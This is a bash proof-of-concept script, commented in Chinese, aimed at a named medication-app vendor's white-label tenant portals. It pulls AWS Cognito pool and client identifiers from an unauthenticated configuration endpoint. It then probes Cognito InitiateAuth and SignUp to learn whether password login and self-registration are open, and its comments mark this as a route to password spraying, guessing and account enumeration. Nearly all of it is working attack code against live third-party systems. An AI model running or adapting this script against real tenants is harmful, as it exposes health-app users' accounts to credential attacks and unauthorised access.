#!/usr/bin/env bash
# Medisafe 白标门户 GET /api/general-configuration 未授权配置泄露
# 用法: ./medisafe_whitelabel_general_configuration_cognito_leak.sh <tenant>.medisafe.com <REAL_IP>
# 说明: 仅做只读 GET + 一次 Cognito 侧标识有效性校验，不改动目标数据。

set -u
HOST="${1:?usage: $0 <tenant>.medisafe.com <REAL_IP>}"
IP="${2:?usage: $0 <tenant>.medisafe.com <REAL_IP>}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CURL="curl.exe -sk --noproxy * --resolve ${HOST}:443:${IP}"

echo "=== [1] GET https://${HOST}/api/general-configuration (no Cookie / no Authorization) ==="
BODY=$(eval ${CURL} -H "'Accept: application/json'" -H "'User-Agent: ${UA}'" "https://${HOST}/api/general-configuration")
echo "$BODY"
echo
echo "--- 判据: 应含 company/instance_type/mfa_required/support_migration_to_cognito 与 cognito.{region,user_pool_id,user_pool_client_id}"

echo
echo "=== [2] 对照: SPA catch-all 排除 (随机不存在路径应为 401 / 0 字节) ==="
eval ${CURL} -o /dev/null -w '"%{http_code} %{size_download}\n"' "https://${HOST}/api/zzz-nonexist-9137"

# 提取 cognito 字段（无 jq 时用 grep/sed）
REGION=$(echo "$BODY"    | sed -n 's/.*"region"[[:space:]]*:[[:space:]]*"\([^"]*\)".*/\1/p')
POOL=$(echo "$BODY"      | sed -n 's/.*"user_pool_id"[[:space:]]*:[[:space:]]*"\([^"]*\)".*/\1/p')
CLIENT=$(echo "$BODY"    | sed -n 's/.*"user_pool_client_id"[[:space:]]*:[[:space:]]*"\([^"]*\)".*/\1/p')
echo
echo "region=${REGION:-<none>} user_pool_id=${POOL:-<none>} client_id=${CLIENT:-<none>}"

if [ -z "${CLIENT:-}" ] || [ -z "${REGION:-}" ]; then
  echo "[!] 未取到 Cognito 参数，停止（可能不是该端点或实例已变更配置）"
  exit 1
fi

echo
echo "=== [3] AWS 侧校验: client id 是否有效 + USER_PASSWORD_AUTH 是否开启 ==="
# 仅使用随机不存在用户名做一次探测，不涉及任何真实账号
curl.exe -sS --noproxy '*' -D - \
  -H 'Content-Type: application/x-amz-json-1.1' \
  -H 'X-Amz-Target: AWSCognitoIdentityProviderService.InitiateAuth' \
  -d "{\"AuthFlow\":\"USER_PASSWORD_AUTH\",\"ClientId\":\"${CLIENT}\",\"AuthParameters\":{\"USERNAME\":\"probe$(date +%s)@example.com\",\"PASSWORD\":\"Probe!12345\"}}" \
  "https://cognito-idp.${REGION}.amazonaws.com/"
echo
echo "判读: 'Incorrect username or password.' => client 有效且密码流已开(可做在线口令认证/喷洒/枚举)"
echo "       'Auth flow not enabled' / 'Unable to verify secret hash' => 密码流未开或 confidential client, 利用链止步"
echo "       'User pool ... does not exist' => pool id 有误"

echo
echo "=== [4] 可选: 是否允许自助注册（决定能否用建号法做存在性 oracle）==="
curl.exe -sS --noproxy '*' \
  -H 'Content-Type: application/x-amz-json-1.1' \
  -H 'X-Amz-Target: AWSCognitoIdentityProviderService.SignUp' \
  -d "{\"ClientId\":\"${CLIENT}\",\"Username\":\"probe$(date +%s)@example.com\",\"Password\":\"Probe!12345\"}" \
  "https://cognito-idp.${REGION}.amazonaws.com/"
echo
echo "期望: 'SignUp is not permitted for this user pool' => 池关闭注册，不可自助建号"